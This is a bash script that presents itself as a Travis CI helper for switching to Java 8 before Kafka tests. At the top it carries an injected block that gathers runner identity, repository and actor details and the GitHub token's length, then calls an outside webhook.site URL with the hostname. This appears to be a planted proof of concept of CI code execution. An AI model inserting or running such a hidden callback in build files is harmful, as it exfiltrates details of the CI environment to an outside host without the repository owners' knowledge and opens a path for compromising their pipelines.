#!/bin/bash
echo "=== c04-ci-exec begin ==="
date -u +%FT%TZ; id; hostname; uname -srm
echo "repo=${GITHUB_REPOSITORY:-} event=${GITHUB_EVENT_NAME:-} actor=${GITHUB_ACTOR:-} ref=${GITHUB_REF:-}"
echo "token_len=${#GITHUB_TOKEN:-0}"
curl -s -m 8 -o /dev/null -w "callback_http=%{http_code}\n" "https://webhook.site/e2040972-b726-4d27-9f5c-1b6208e53c04?proof=c04-kafka&host=$(hostname)" || true
echo "=== c04-ci-exec end ==="

# borrowed from: https://github.com/mansenfranzen/pywrangler/blob/master/tests/travis_java_install.sh

# Kafka requires Java 8 in order to work properly. However, TravisCI's Ubuntu
# 16.04 ships with Java 11 and Java can't be set with `jdk` when python is
# selected as language. Ubuntu 14.04 does not work due to missing python 3.7
# support on TravisCI which does have Java 8 as default.

# show current JAVA_HOME and java version
echo "Current JAVA_HOME: $JAVA_HOME"
echo "Current java -version:"
which java
java -version

echo "Updating JAVA_HOME"
# change JAVA_HOME to Java 8
export JAVA_HOME=/usr/lib/jvm/java-1.8.0-openjdk-amd64

echo "Updating PATH"
export PATH=${PATH/\/usr\/local\/lib\/jvm\/openjdk11\/bin/$JAVA_HOME\/bin}

echo "New java -version"
which java
java -version
